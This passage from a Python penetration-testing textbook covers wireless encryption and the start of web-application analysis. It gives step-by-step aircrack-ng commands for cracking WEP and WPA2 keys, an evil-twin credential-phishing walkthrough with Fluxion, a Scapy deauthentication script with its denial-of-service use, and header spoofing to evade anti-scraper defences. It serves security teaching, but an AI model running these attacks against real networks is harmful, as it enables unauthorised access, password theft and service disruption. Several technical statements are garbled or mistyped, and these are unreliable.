We learnt in brief about wireless encryption in *[Chapter 1](#c01.xhtml)*, but we will go deeper into the topic to understand encryption and its weak points.

# [Wired Equivalent Privacy (WEP)](#toc.xhtml_s211a)

**Wired Equivalent Privacy** (**WEP**) was the most used security protocol in the world. It was the first security protocol being implemented. WEP can be hacked in a few sounds because the WEP key uses a clear-text message sent from the client, then it is encrypted and returned using a pre-shared key.

WEP has different key sizes; the common key lengths are 64 bits however, it was increased to 128 or 256 bits, but 128 is still most implemented and uses RC4 key scheduling. The WEP flaws not only in key management but also in the issue that the access point uses the same key for all clients.

In the first stage, the clients send the authentication request to the access point and then the access point replies with a clear text challenge, the client sends the challenge text encrypted using the WEP key to the access point, at the final stage the access point decrypts the request and if it matches it sends a reply.

That means if an attacker can access the key, then he/she can compromise all clients. So, the attacker just needs to sniff the returned authentication frames to identify the key, which is only 104-bit.

WEP algorithm has many issues. As we have known above, the WEP key is b4-bits entered in 10 hexadecimal, it gives 4 bits which in total is 40 bits and the remaining is the initialization vector (IV) which is used to initialize the keystream that is generated by RC4 and IV is only 24 bits. As we can see that the IV is too small and being sent in clear text, so it’s easy to know the 104-bit key by capturing between 2000 and 4000 packets. Yes, WEP security issues have been fixed by WPA and WPA2 but many access points during those days still used WEP encryption and it’s important to understand how it starts.

# [Cracking WEP Key](#toc.xhtml_s212a)

Learning practically will let us understand how to crack the WEP. We will use the **`aircrack`** tool. The concept behind cracking the WEP is easy, it just needs to capture a significant number of IV’s or capture enough data packets to recover the key.

The practical way will make us understand how to crack WEP and capture the packets to identify the key. We need three tools that exist in Kali Linux:

*   **`aircrack`**: This cracks the IV’s,
*   **`airodump`**: It grabs the IV’s
*   **`aireplay`**: This is the packet injection to attack the access point.

First of all, you need to have an adapter that supports injection. You can know if your adapter supports the injection or not by typing (**`iwconfig`**) and you will get the following output as shown in *[Figure 7.3](#c07.xhtml_fig7_3)* and also show your network adapter that needs to be used:

![](images/Figure-7.3.jpg)

**Figure 7.3:** iwconfig – Identifies the adapter that supports injection

Make sure that you are close enough to the access point to be able to send and receive packets and don’t forget that if you can receive packets that do not mean you can send packets to the access point.

The first step we need to apply is to put our network adapter in the monitor mode by typing the following command **`sudo airmon-ng start waln0`** as we will see in the following *[Figure 7.4](#c07.xhtml_fig7_4)*:

![](images/Figure-7.4.jpg)

**Figure 7.4:** Put the network adapter in the monitor mode

As we can see in *[Figure 7.4](#c07.xhtml_fig7_4),* we put our network adapter in the monitor mode (**`wlan0mon`**). To be able to crack the WEP network we need to know not only the SSID name but also the MAC address of the access point by typing the following command **`airodump-ng wlan0mon`**:

![](images/Figure-7.5.jpg)

**Figure 7.5:** airodump-ng scan for available networks

As we can see in *[Figure 7.5](#c07.xhtml_fig7_5)*, **`airodump`** scans the available access points and shows us SSID’s name along with the MAC address and encryption type, we are interested in SSID name (**`yehia`**) which shows the WEP encryption.

The next step is to start capturing the weak IVs that is going out of the access point to be able to crack the WEP by typing the following command **`airodump-ng –c 11 –w wep –bssid E0:B9:E5:B4:6D:17 wlan0mon`** as we can see in *[Figure 7.6](#c07.xhtml_fig7_6)*:

![](images/Figure-7.6.jpg)

**Figure 7.6:** ariodump-ng capturing weak IV’s

Let’s explain the preceding command:

*   **`-c 11`**: Indicates the access point channel which is number **`11`**.
*   **`--bssid`**: Indicates the MAC address of the access point.
*   **`-w`**: Indicates the name of the file you want to save the captured IVs in.
*   **`-i`**: It is optional if you want to capture only the IVs and discard other data.

The next step is to use **`aireplay-ng`** to send fake authentication to the access point to make the access point accept our packet, so our MAC address needs to be associated with the access point otherwise, the access point will ignore our packet and send to us a **DeAuthentication** packet so the new IV’s will be created as the access point rejects our injected packets. To send the fake authentication packet we type the following command **`aireplay-ng -1 0 –a E0:B9:E5:B4:6D:17 wlan0mon`**:

![](images/Figure-7.7.jpg)

**Figure 7.7:** ariodump-ng capturing weak IV’s

As we can see in *[Figure 7.7](#c07.xhtml_fig7_7),* we have sent our fake authentication packet and the access point replied that the authentication was successful, if you got a **DeAuthentication** packet you just have to try again.

There are several techniques to use when it comes to packet injection like the ARP Request Replay, Replay Previous ARP, or "-p 0841" Technique. In our case here, we will use the "-p 0841" technique. This technique allows us to choose a specific packet to inject. That can occur in two ways the first one is to capture a live packet or to capture from the PCAP file.

Access points will repeat the packets that are set for the broadcast MAC address. The MAC address that is FF:FF:FF:FF:FF FF which is an ARP request has that ability. Remember the packet must come from a WiFi client a to wired network, so, to apply that we type the following command **`aireplay-ng -2 -p 0841 -c FF:FF:FF:FF:FF:FF -b E0:B9:E5:B4:6D:17 wlan0mon`**. Let’s explain the command:

*   **`-2`**: Means interactive replay
*   **`-b`**: Means the MAC address of the access point
*   **`-d`**: Means to choose the packets with a broadcast destination:

![](images/Figure-7.8.jpg)

**Figure 7.8:** airplay-ng packet injection

As we can see in *[Figure 7.8](#c07.xhtml_fig7_8),* we have captured a packet and it will ask us if we want to inject that packet if we type yes, it will start the injection.

Note that it must read at least 5000 packets to be able to crack the key. The last step is to use **`aircrack`** to crack the WEP key by typing the command **`aircrack-ng web*.cap`**:

![](images/Figure-7.9.jpg)

**Figure 7.9:** aircrack-ng decrypting WEP Key

As we can see in *[Figure 7.9](#c07.xhtml_fig7_9),* **`aircrack-ng`** has found the WEP encryption key.

# [WiFi Protected Access (WPA)](#toc.xhtml_s213a)

WPA comes to improve the WEP security issues, it still has poor security but is more secure than WEP and WPA. It comes with **Temporal Key Integrity Protocol** (**TKIP**) which is more secure encryption than the WEP, but later TKIP was replaced by **Advanced Encryption Standard** (**AES**). Most WPA configuration used during those days was Pre-Shared Key (PSK) that uses 256-bit.

Also, WPA comes with the message integrity checks to check if the attacker captures any packets between the access point and clients. WPA makes it more secure more than WEP as it uses different encryption keys for every packet.

WPA keys can be managed in different ways:

*   **WPA Enterprise**: Which is an external authentication server and EAP.
*   **WPA Personal**: Which uses pre-shared keys without the need for any additional servers.

Both implantations generate the master key for the client and the access point. Also, WPA implements the 4-way handshake and group key handshake which generates a new key handshake. These generations occur to exchange data keys between the access point and client and verify both of them and know the master key.

# [WiFi Protected Access ll(WPA2)](#toc.xhtml_s214a)

Later, WAP2 was released and it has enhanced security and made configuring the access points easier, WPA2 uses AES instead of TKIP, WAP2-AEs is similar to WAP2-CCMP if the password is short then it can be cracked by the brute force attack since nothing prevents the attacker from capturing the network traffic. As the recommended password is 8 characters, but if the password forms 14 characters, it will be enough to defeat the most brute force attacks. WPA2 also has two versions the same as that the WAP office and enterprise use. We will see the main comparison between them in the following diagram:

![](images/Figure-7.10.jpg)

**Figure 7.10:** WAP2 Home Vs Enterprise

As we can see in *[Figure 7.10](#c07.xhtml_fig7_10),* the main difference between WPA2 home and enterprise is that enterprise applying AES for CCMP is essential. The enterprise version deals with 802.11i and it uses the authentication protocol 802.1x which allows the Wi-Fi device to be authenticated by credentials (username and password) which uses the EAP-TTLS/PAP protocol or security certificate using the EAP-TLS protocol.

How does the connection work? So simply the client associates and authenticate with the **access point** (**AP**), who passes this to the RADIUS server using EAP. When the RADIUS server authenticates the client, it replies to the access point plus a random AES 256-bit master key (PMK) to encrypt data for the current session only.

Deploying WPA2 enterprise requires the organization to deploy the RADIUS server.

On its perimeter it can be in the (cloud) so the access points need to be configured with the encryption and RADIUS server information and from the client-side, we need to configure the OS with encryption and IEEE 802.1x settings and then you will be able to connect to the enterprise WI-FI.

WPA2 has another security issue which is the **WI-FI Protected Setup** (**WPS**) that allows the attacker to use tools to recover WPS PIN in 4-10 hours. Recently, WPA2 suffered from the KRACK attack.

KRACK attacks exploits WPA2 so the attacker can steal the data that is transmitted over the network like credit card numbers, login credentials, or any data being delivered over the web. The attacker can use the KRACK attack and conduct man-in-the-middle attacks to make the victim visit fake websites or injecting malicious code into a real website.

How does a KRACK attack work? WPA2 being established through a four-way handshake when the user tries to reconnect to the network the whole process of a four-way handshake is not being implemented but instead the third part of the four-way handshake needs to be retransmitted for faster connection. So, the access point sends the third part of a four-way handshake many times to ensure the connection succeeds. The exploit occurs in that step:

![](images/Figure-7.11.jpg)

**Figure 7.11:** KRACK Attack

As we can see in *[Figure 7.11](#c07.xhtml_fig7_11),* the attacker can clone the WiFi network the same as the user was previously connected to. The clone network can give internet access to the user so he/she will not identify the difference. So, simply when the user tries to reconnect, the attacker will force the user to reconnect to his/her cloned network, positioning him/herself as a man-in-the-middle.

The attacker keeps resending the third part of the handshake to the user and each time the user accepts the request some data is being decrypted. Also, the attacker can establish this series of communication to crack the encryption key. Once the attacker cracks the WPA2 key, he/she can use SSLSTIP to force the user to visit the HTTP website and steal sensitive information.

# [Cracking WAP/WPA2 Key](#toc.xhtml_s215a)

As we have known before, WPA and WPA2 can be cracked using the brute force attack if the WI-FI uses weak or known passwords, we are going to use **`aircrack-ng`** to conduct a brute force attack:

![](images/Figure-7.12.jpg)

**Figure 7.12:** airmon-ng scan available networks

As we see in *[Figure 7.12](#c07.xhtml_fig7_12),* we used **`airmon-ng`** to scan the available networks within the 2.4GHz using the same command we sued in WEP. We are interested in the 3102 network which is WPA2 and uses PSK/CCMP:

![](images/Figure-7.13.jpg)

**Figure 7.13:** airmon-ng DeAuth packets and capture handshake

In *[Figure 7.13](#c07.xhtml_fig7_13)* we have sent the de-authentication packets to broadcast through this command (**`aireplay-ng -0 0 –a [AP MAC] wlan0mo`**n) so we can capture the handshake. Note that sending a long attack will prevent the device from connecting. You can see also we have captured the handshake:

![](images/Figure-7.14.jpg)

**Figure 7.14:** aircrack-ng Crack WPA2

In *[Figure 7.14](#c07.xhtml_fig7_14)* we used **`aircrack-ng`** to crack the WPA2 key using the dictionary attack through this command **`aircrack-ng /root/dictionary.txt wpa2.cap`**.

# [WPA/WPA2 Phishing Attack (Evil Twin)](#toc.xhtml_s216a)

The evil twin attack is different from a brute force attack as it is a social engineer attack, simply it creates a fake access point similar to the real one deceiving the user/clients to put the credential of the real access point into the fake one, we can call it a wireless phishing attack. One of the famous tools that can conduct this attack is Fluxion. **[https://github.com/FluxionNetwork/fluxion](https://github.com/FluxionNetwork/fluxion)**.

The fluxion tool is a social engineering tool that is made for wireless WPA/WPA2, so let’s prepare our attack. When you open fluxion, it will show two attack mechanisms - Captive Portal – Evil Twin and Handshake Snooper, as we can see in *[Figure 7.15](#c07.xhtml_fig7_15)*:

![](images/Figure-7.15.jpg)

**Figure 7.15:** Fluxion Attack Mechanisms

Once you select the target network, remember to use an interface that supports the monitor mode to capture network packets, so first, we need to grab the handshake to ensure the clients submit the right password.

In this mechanism, we have two methods – Passive, this method can be used when we target one client and he/she is far away from the access point it’s completely silent and undetectable, but the disadvantage is taking a long time until the client connects again. Aggressive, this method disconnects the connected clients from the access point and during the process, it captures the 4-way handshake:

![](images/Figure-7.16.jpg)

**Figure 7.16:** Fluxion Capture 4-way Handshake

As we can see in *[Figure 7.16](#c07.xhtml_fig7_16),* once fluxion captures the 4-way handshake, it will ask you to select another attack, in aggressive mode also there is hash verification which determines if we captured enough frames to verify the password or not.

The verification occurs in two ways either simultaneously (asynchronously) or (synchronously). Asynchronously will run while capturing the data which could cause the system to slow down. Synchronously will halt the capturing before checking the handshake but it will stop listening while checking the handshake:

![](images/Figure-7.17.jpg)

**Figure 7.17:** Fluxion Captive Portal

In the captive portal, you have the option to select to create the SSL certificate or disable the SSL certificate, in case you don’t have a personal certificate, fluxion offers to create a generic one but be aware that the generic certificate will not be trusted by any device and it will give warnings to the clients. Disabling the certificate will make the captive portal accept the un-encrypted connections. Once the attack is done many windows will open and the users will be forced to connect to the fake access point as we can see in *[Figure 7.17](#c07.xhtml_fig7_17)*:

![](images/Figure-7.18.jpg)

**Figure 7.18:** Fake Access points by Fluxion

As we can see in *[Figure 7.18](#c07.xhtml_fig7_18)* the fake access point portal has been created, once the client is connected to it, it will open the captive portal and ask for the password, once the client enters the password it will appear at Fluxion *[Figure 7.17](#c07.xhtml_fig7_17)*.

# [WiFi Protected Access lll (WPA3)](#toc.xhtml_s217a)

As we saw earlier, WAP/WPA2 still suffer from critical issues. WPA3 has been released for better security implementation like the adoption of **Protected Management Frames** (**PMF**) on all certified clients, PMF protects the multicast and unicast management action frames, this protection is against eavesdropping and fogging. Public WI-FIs are protected against eavesdropping by using **Opportunistic Wireless Encryption** (**OWE**) which is a replacement for the old 802.11, so the data is encrypted even if you didn’t enter the password by using **Individualized Data Protection** (**IDP**) which allows every authorized session that has its encryption token.

WPA3 also ensure vendors conduct regular checks on the certified clients and provide a higher cryptographic suite which is 128-bit. WPA3 disables the legacy protocols. WPA3 uses **Simultaneous Authentication of Equals** (**SAE**) handshake or the dragonfly handshake which protocols the WI-FI from the brute force attacks by allowing only one password guess per session. Even if the password was compromised it can’t be used again as WPA3 which has a new set of encryption keys that are generated every time the WAP3 connection is a success.

WPA3 has replaced (WPS) and uses **WI-FI Device Provisioning Protocol** (**DPP**) to add new devices using the QR code or password. Also, WPA3 comes with two versions of home and enterprise. For enterprise it uses 192-bit key sizes aligned with **National Security Algorithm** (**CNSA**) Suite, which is harder to attack:

![](images/Figure-7.19.jpg)

**Figure 7.19:** Different wireless version comparison

As we can see in *[Figure 7.19](#c07.xhtml_fig7_19),* we have seen the security improvement being implemented from WEP to WPA3\. Since we have a basic understanding of different wireless versions and their encryptions along with their security issues, we will see how to use Python to serve the wireless security assessment.

# [Wireless (SSID) Using Python](#toc.xhtml_s218a)

Since we know how the wireless network works in the background and to understand the 802.11 packet header, we will move to the practical part. We will learn how to create a Python script to scan the wireless SSID using the **`scapy`** module, but first, let us know how Scapy deals with the WLAN frames:

![](images/Figure-7.20.jpg)

**Figure 7.20:** Scapy WLAN Frames

As we can see in *[Figure 7.20](#c07.xhtml_fig7_20),* we open scapy CLI and we can see the protocol options and layer by typing **`ls (DOT11)`**, which is an 802.11 layer, we see the AP and clients MAC addresses. The following table shows Scapy 802.11 layers:

| **Dot11** | **802.11** | **Dot11Elt** | **802.11 Information Element** |
| Dot11ATIM | 802.11 ATIM | Dot11ProbeReq | 802.11 Probe Request |
| Dot11AssoReq | 802.11 Association Request | Dot11ProbeResp | 802.11 Probe Response |
| Dot11AssoResp | 802.11 Association Response | Dot11QoS | 802.11 QoS |
| Dot11Auth | 802.11 Authentication | Dot11ReassoReq | 802.11 Reassociation Request |
| Dot11Beacon | 802.11 Beacon | Dot11ReassoResp | 802.11 Reassociation Response |
| Dot11Deauth | 802.11 Deauthentication | Dot11WEP | 802.11 WEP packet |
| Dot11Disas | 802.11 Disassociation | RadioTap | RadioTap dummy |

**Table 7.1:** Scapy 802.11 layers

In *[Figure 7.20](#c07.xhtml_fig7_20)*, we have done a test which sends the Dot11 frame from the access point to the clients by typing the following: **`packet = Dot11(addr1="7c:8b:ca:67:e0:6f", addr2="00:c0:ca:76:30:b7", add3="00:c0:ca:76:30:b7" type=2,subtype= 4`**). This command mentions **`addr1`** which is the destination MAC and **`addr2`** is the source and **`addr3`** is BSSID MAC address, **`Type 2`** and **`subtype=4`** indicates the null frame. If we open Wireshark for packet, it will show the packet as following *[Figure 7.21](#c07.xhtml_fig7_21)*:

![](images/Figure-7.21.jpg)

**Figure 7.21:** Scapy WLAN Frames

Now let’s create a Python script that can scan wireless access points within the range using **`scapy`**. As we have read before in this chapter, access points will always send frames holding information like SSID, channel, and so on, to all close wireless devices, so our script login is very simple which is sending beacon frames:

![](images/Figure-7.22.jpg)

**Figure 7.22:** Scapy Scan Wireless Networks

As we can see in *[Figure 7.22](#c07.xhtml_fig7_22),* we have imported the **`scapy`** module and threading for running function at the same time and we imported the pandas module which provides a flexible and fast data structure, you can install pandas by **`pip3 install pandas`**. In line 7, we have set up the network data frame which holds the close access points which check the sniffed packet has a beacon layer. In line 8, we have set the index to BSSID which has the access point MAC, because the MAC is unique for every access point.

In line 10, we have created a function called **`callback`**. In lines 12 and 13, we extracted the MAC address of the network by using the packet object in **`scapy`** and grabbed the name of the network. In line 14, we grabbed the network stats. In lines 15 and 16, we grabbed the WiFi channel and the encryption type (WEP – WPA or WPA2).

From lines 20 till 24, we created a function **`OSS`** which is another thread that prints the network data frame, since the **`sniff()`** function runs in the main thread. From line 27 till line 33, that makes sure that we change the channel using the **`iwconfig`** command as we are listening in on the channel:

![](images/Figure-7.23.jpg)

**Figure 7.23:** Scapy Scan Wireless Networks

In *[Figure 7.23](#c07.xhtml_fig7_23),* it’s the main function of our script above which takes the interface from us which you need to make sure is in the monitor mode through (**`airmon-ng start wlan0`**). When we execute our script, it will give us the following results:

![](images/Figure-7.24.jpg)

**Figure 7.24:** Scapy Scan Wireless Networks

As we can see in *[Figure 7.24](#c07.xhtml_fig7_24)*, the script has identified the nearby wireless stations with information like SSID, channel, and encryption type.

# [Death Authentication Using Python](#toc.xhtml_s219a)

Previously, we have learned to use the death authentication method to the access point to disconnect the clients, but there is another method that uses death authentication against one of the clients and we do that to force the client to reconnect to the access point and to capture the 4 way-handshake or to force him/her to connect to our fake access point (Evil Twin). So, we need to create a script using **`scapy`** to send death authentication packets:

![](images/Figure-7.25.jpg)

**Figure 7.25:** Scapy Deauth Packets

In *[Figure 7.25](#c07.xhtml_fig7_25),* we have imported the scapy and colorama module. In line 5, we have created a function **`deauth`**. Scapy has a **`Dot11Deauth()`** packet class which is sent death packets and we choose value number 7 which is a frame received from a non-associated station. You will know more about Deauth Reason Codes in chapter references.

Also in the function, we have set verbose to value 1 as we can see the results while sending the Deauth packets. In line 6, we have set the AP requesting a de-authentication from the client, that is why we set the destination MAC to the client MAC address, and the source set to access point MAC address. Note, if we change the target MAC to FF:FF:FF:FF:FF:FF it will cause a complete denial of services, which means the clients cannot connect to the access point.

In line 5, we have set the inter to (0.1) which is sending the packets every 0.1 seconds that makes the client disconnect for 10 seconds. From line 10 till the end, the main function is that we take the client and MAC address from us and how many packets we want to send, we used the **`if`** function for the count variable, to give us the option. If want then it changes the value to (0) and it will continue sending forever:

![](images/Figure-7.26.jpg)

**Figure 7.26:** Scapy Deauth Packets

As we can see in *[Figure 7.26](#c07.xhtml_fig7_26),* we have put the source and destination MAC and number of packets 100 and mentioned our interface which is in the monitor mode, and the client is successfully disconnected for 10 seconds.

# [Summary](#toc.xhtml_s220a)

In this chapter, we started by learning about the 802.11 packet headers and wireless frequency and channels moving to Wireless BSSID & SSID & ESSID. We have learned about wireless encryption and its key strength and weaknesses points. We have learned how to use aircrack tools family to crack WEP and WPA/WPA2 and how to use Fluxion to conduct a phishing attack against WPA/WPA2.

Also, we have learned how to create a script that can scan the nearby wireless networks and grab the information we need about them like BSSID, SSID, channel, and encryption type. We also learned how to create a script that can send a Deauth packet to clients and capture the 4-way handshake.

In the next chapter, we learn how to use Python with the different HTTP methods like GET, POST, TRACE, and so on you will gain the skills of how to use the requests and beautiful soup modules. And you will learn how to extract information from web applications like cookies, links, documents, and much more.

# [Multiple Choice Questions](#toc.xhtml_s221a)

# [General Questions](#toc.xhtml_s222a)

1.  True or false: 802.11b: This version works in the 2.4 GHz frequency and handles data up to 11 megabits per second.
2.  True or false: BBSID (Basic Service Set Identifiers): is used across multiple access points. We can identify the information of the current wireless network.
3.  True or false: The information like channels, BSSID and SSID, and so on is called Beacon Frame.
4.  True or false: (aireplay-ng) is used to send fake authentication to the access point
5.  True or false: WPA2 uses Advanced Encryption Standard (AES) instead of TKIP.
6.  True or false: WPA2 enterprise does not require the organization to deploy (RADIUS) server
7.  True or false: The Evil Twin attack is different from a brute force attack as it is a social engineer attack
8.  True or false: WPA3 uses Simultaneous Authentication of Equals (SAE) handshake or Dragonfly

# [Programming Questions](#toc.xhtml_s223a)

1.  True or false: Dot11AssoReq: is for 802.11 Probe Response
2.  True or false: You can see the protocol options and layers by typing ls (DOT11)
3.  True or false: Scapy has Dot11Deauth() packet class which is sent death packets
4.  True or false: If we set the target MAC to FF:FF:FF:FF:FF:FF it will cause a complete denial of services the layer back.

# [Answers](#toc.xhtml_s224a)

# [General Questions](#toc.xhtml_s225a)

1.  True
2.  False
3.  True
4.  True
5.  True
6.  False
7.  True
8.  True

# [Programming Questions](#toc.xhtml_s226a)

1.  False
2.  True
3.  True
4.  True

# [Questions](#toc.xhtml_s227a)

# [Programming Challenge](#toc.xhtml_s228a)

A penetration tester conducts an internal wireless assessment at a large corporation and she didn’t find any WEP networks. She tried to crack WPA2 using the dictionary method and was successful. She will create a fake access point using scapy to deceive the employees to connect at her fake access point. (Create that script).

# [Further Readings](#toc.xhtml_s229a)

*   **Scapy Dot11Documentation: [https://scapy.readthedocs.io/en/latest/api/scapy.layers.dot11.html](https://scapy.readthedocs.io/en/latest/api/scapy.layers.dot11.html)**
*   **802.11 Association Status, 802.11 Deauth Reason codes: [https://community.cisco.com/t5/wireless-mobility-documents/802-11-association-status-802-11-deauth-reason-codes/ta-p/3148055](https://community.cisco.com/t5/wireless-mobility-documents/802-11-association-status-802-11-deauth-reason-codes/ta-p/3148055)**

# [CHAPTER 8](#toc.xhtml_c08)

# [Analyze Web Applications with Python](#toc.xhtml_c08)

So far, we have learned how to use Python 3 in infrastructure penetration testing including cracking, networks, wireless, and network monitoring. However, almost all the organizations or government entities have external and internal web applications that serve different tasks like clients, internal network data, or web services that serve a mobile application, this makes the web application security assessment essential for organizations and attackers.

In this chapter, we will start to read about the different HTTP methods that are the main languages when we try to find web security vulnerabilities and also how to use Python 3 or its methods. Also, we are going to read about the different Python web application modules. And finally, how to grab extract information from web applications like cookies, links, and other files.

# [Structure](#toc.xhtml_s230a)

In this chapter, the following topics will be covered:

*   HTTP Methods with Python
*   Python Modules (Beautiful Soup and Requests)
*   Parsing URL’s
*   Extract Cookies
*   Extract Images and Documents
*   Hidden Web Directories
    *   Images Metadata

# [Objectives](#toc.xhtml_s231a)

By the end of this chapter, you will understand:

*   HTTP methods and will create Python scripts using the HTTP methods like GET, POST, PUT, and so on.
*   Python modules (Beautiful Soup and Requests) and how to create a script using them to parsing URLs from different web applications.
*   Create scripts to extract cookies and live sessions from web applications.
*   How to use Python to extract images and documents from web applications.
*   How to use Python modules to extract image metadata like date and time, camera module, and geolocation.
*   How to use Python to scan the web application for hidden web directories using dictionary files.
*   How to use Scrapy module to parse URLs from dynamic web application pages.

# [HTTP Methods with Python](#toc.xhtml_s232a)

Web applications work either in HTTP or HTTPS protocol, communication occurs between client/users through requests and response, so as the user sent a request to the website, it takes the request and forwards it to the webserver or backend and then we receive the response that holds what we requested.

Web application requests have many types, those types are called HTTP methods, like GET which I request data or POST which I want to send data like credentials on the login page, and there are many other methods as the following:

| **HTTP Methods** |
| **`GET`** | GET Request means to retrieve information/data |
| **`POST`** | POST request means to send data to the webserver: information, credentials, and uploading. |
| **`HEAD`** | Same as GET, but only submits the status line and header section. |
| **`TRACE`** | It's for a message loop-back to test along the path to the target resource. |
| **`PUT`** | It replaces all the current representations of the web resource with the uploaded content. |
| **`DELETE`** | It removes the current representations of the web resource given by URI. |
| **`CONNECT`** | This method establishes a tunnel to the web server that is identified by the target resource. |
| **`OPTIONS`** | It explains the communication options for the target. |
| **`PATCH`** | This method is used to apply partial modifications to a target resource. |

**Table 8.1:** HTTP Methods

Now let’s get practical and use different HTTP methods with Python 3, for example, let’s create a simple **`GET`** method request.

**Note: For the purpose of testing our scripts you need to install a web server on your virtual machine like XAMPP from [https://www.apachefriends.org/download.html](https://www.apachefriends.org/download.html) or you can install apache on Linux from that command** **`sudo apt install apache2`:**

![](images/Figure-8.1.jpg)

**Figure 8.1:** Python GET Request

As we see in *[Figure 8.1](#c08.xhtml_fig8_1),* we have imported the **`urllib`** module which is a standard Python library that uses **`http.client`** which implements the client-side of the HTTPS and HTTP protocol. Also, **`urllib.request`** is allowing us to open, create, or fetch the URL objects before making any requests.

We imported **`urrlib.parse`** which is a module that has been used for matching RFC on URL locators and it supports many URL schemes like file, http, https, imap, sip, telnet, and so on and many others.

In the preceding script, we have mentioned the target URL which is the XAMPP we installed in our operating system and sent the URL to the **`stdin`** of a CGI to read the data which is returned to us. When we execute our script, it will give us the following results:

![](images/Figure-8.2.jpg)

**Figure 8.2:** Python GET Request - Results

As we can see in *[Figure 8.2](#c08.xhtml_fig8_2),* when you execute the script with the GET request, it returns the response to us in the Terminal. Now we will create a script that will send a POST request to the web server, for the test you need to install **Damn Vulnerable Web App** (**DVWA**) which is a PHP/MySQL web application, design for testing your skills in hacking web applications. You can download DVWA from **[http://www.dvwa.co.uk/](http://www.dvwa.co.uk/)** then perform the following steps:

1.  After you download DVWA, extract the compressed file on **`htdocs`** in that path **`C:\xampp\htdocs\DVWA`**.
2.  You need to apply some configurations, for that you need to open the folder (**`config`**) and change the file name inside from **`config.inc.php.dist`** to **`config.inc.php`**.
3.  You need to edit the **`config.inc.php`** file and remove the **`P@ssw0rd`** from **`$_DVWA['db_password']`** and change it to blank. Also, you need to change from the username **`dvwa fro $_DVWA[ 'db_user']`** and make it **`root`**.
4.  You need to change **`allow_url_fopen`** and **`allow_url_include`** in **`php.ini`** file from On to Off. Finally, restart DVWA and create the database. Login with the default username and password (admin – password).

Now let’s create a **`POST`** request that will submit our login credentials to DVWA. But before we do that, we need to know how the POST request will look like. We need to intercept the requests using Burp Suite:

![](images/Figure-8.3.jpg)

**Figure 8.3:** Python POST Request

As we can see in *[Figure 8.3](#c08.xhtml_fig8_3),* we intercepted the post and we can see the request has the credentials and **`crsf`** token. So we need to create a script that can submit the **`post`** request:

![](images/Figure-8.4.jpg)

**Figure 8.4:** Python POST Request

As we can see in *[Figure 8.4](#c08.xhtml_fig8_4),* we imported the requests module which the standard library in Python allows us to make HTTP requests and have other features like passing parameters in URLs and sending custom headers and SSL verification. We also imported the **`BeautifulSoup`** module which is a library that pulls the data out of the HTML and XML files and scraps information from web pages.

In line 4, we have mentioned the destination URL. From line 5 to line 8, we have created a function called **`get_token`** which will extract the anti-csrf token and return it to us. In line 10, we submit the login credentials along with the anti-csrf token that we have extracted. When we execute the script, it will give us the following results:

![](images/Figure-8.5.jpg)

**Figure 8.5:** Python POST Request - Results

We can apply other HTTP methods with the request module; in the following script we are going to apply the **`put`** method:

![](images/Figure-8.6.jpg)

**Figure 8.6:** Python Put Request

In *[Figure 8.6](#c08.xhtml_fig8_6)* we have applied the **`put`** method by importing the requests simple API which means all forms of the HTTP methods, and we print the response code if it returns 200:

![](images/Figure-8.7.jpg)

**Figure 8.7:** Python Put Request Results

We can change the requests API to other method like the following:

**`>>> method = requests.put('http://192.168.0.102', data = {'key':'value'})`**

**`>>> method = requests.delete('http://192.168.0.102')`**

**`>>> method = requests.head('http://192.168.0.102')`**

**`>>> method = requests.options('http://192.168.0.102')`**

# [Python Modules (BeautifulSoup and Requests)](#toc.xhtml_s233a)

As we have mentioned before, the **`BeautifulSoup`** module is being used to pull data out of the HTML and XML files and scrap information from the web pages. Also, **`BeautifulSoup`** is useful when it comes to data analysis and machine learning projects which handles scraping websites to gather information. It is also useful for penetration testers when they conduct web applications assessments. BeautifulSoup 4 is compatible with Python 2.7 and Python 3\. You can install **`beautifulsoup4`** by typing this command in your terminal **`$ pip3 install beautifulsoup4 requests`**.

The requests library simply is the standard of making HTTP requests in simple API, like basic and digest authentication – cookies and redirections passing parameters in URLs and sending custom headers, SSL Verification, and many more.

Web scraping is useful when it comes to automating the actions the user does while browsing. These are useful for data research for penetration testers, researchers also use this for SEO monitoring which collects data from client’s websites and many other areas.

# [Parsing URL’s](#toc.xhtml_s234a)

The first thing we do when we start penetration testing of a web application is to collect hyperlinks inside the web pages, to understand the different functionalities of the web applications and if the website connects to other subdomains. We will now create a different script that will collect information from websites:

![](images/Figure-8.8.jpg)

**Figure 8.8:** BeautifulSoup Parsing URL’s

In *[Figure 8.8](#c08.xhtml_fig8_8)* we have imported the **`BeautifulSoup`** and **`requests`** modules. In line 5, is the target web page we need to extract the URLs from it. In line 6, we check if we can access the web page by sending the get request. In line 7, we take the page source code into a variable.

In line 9, we are parsing the text by using **`BeautifulSoup`** by making the data structure out of the web page, so it will be easier to navigate the HTML tags. In line 10, we extracted the **`<a>`** tags into a list. From line 13 to 14, we used the for loop to extract specific tags which are links that have the attribute **`href`**. When we execute the script, we will have the following results:

![](images/Figure-8.9.jpg)

**Figure 8.9:** BeautifulSoup Parsing URL’s - Result

As we can see in *[Figure 8.9](#c08.xhtml_fig8_9),* we got the URLs inside the web page.

In the previous script, we have used the **`soup.find_all()`** method to extract the **`href`** that can be found inside the web page. There is another method which is **`soup.find()`** that only finds the first HTML element, also **`soup.find()`** support finding elements using (**`id`**), for example **`soup.find("a", id="url1")`**.

Not all the elements have (**`id`**), therefore we can use the DOM elements with any attribute. For example: **`soup.find_all(attrs={"data-args": "dir"})`**.

Also, we have used (**`a`**) html tag which is the most common tag along with (**`p`**) which represents a paragraph. But other tags can be used like the following:

| **`<div>`** | **This indicates a division, or area, of the page** |
| **`<b>`** | This bolds any text inside. |
| **`<img>`** | This embeds an image into the document |
| **`<i>`** | This italicizes any text inside |
| **`<form>`** | This creates an input form |

**Table 8.2:** Tags used

There are many other HTML tags; you can read them here **[https://developer.mozilla.org/en-US/docs/Web/HTML/Element](https://developer.mozilla.org/en-US/docs/Web/HTML/Element)**.

Many websites have set defenses to prevent scrapers to reach their data. So we can create a script that bypasses that precaution by spoofing a header, so it will look like a browser:

![](images/Figure-8.10.jpg)

**Figure 8.10:** BeautifulSoup Parsing URL’s

As we can see in *[Figure 8.10](#c08.xhtml_fig8_10),* we have imported the **`requests`** and **`BeautifulSoup`** modules and from line 5 to line 11, we have created a header so it will look like a browser that requests parsing URLs. In line 13, we have put the target website or web page. In line 14, we have created an object that accepts raw content from the response and the second parameter (**`HTML`**) is mention to **`BeautifulSoup`** that is an HTML document. When we execute our script, it will give us the following results:

![](images/Figure-8.11.jpg)

**Figure 8.11:** BeautifulSoup Parsing URL’s - Result

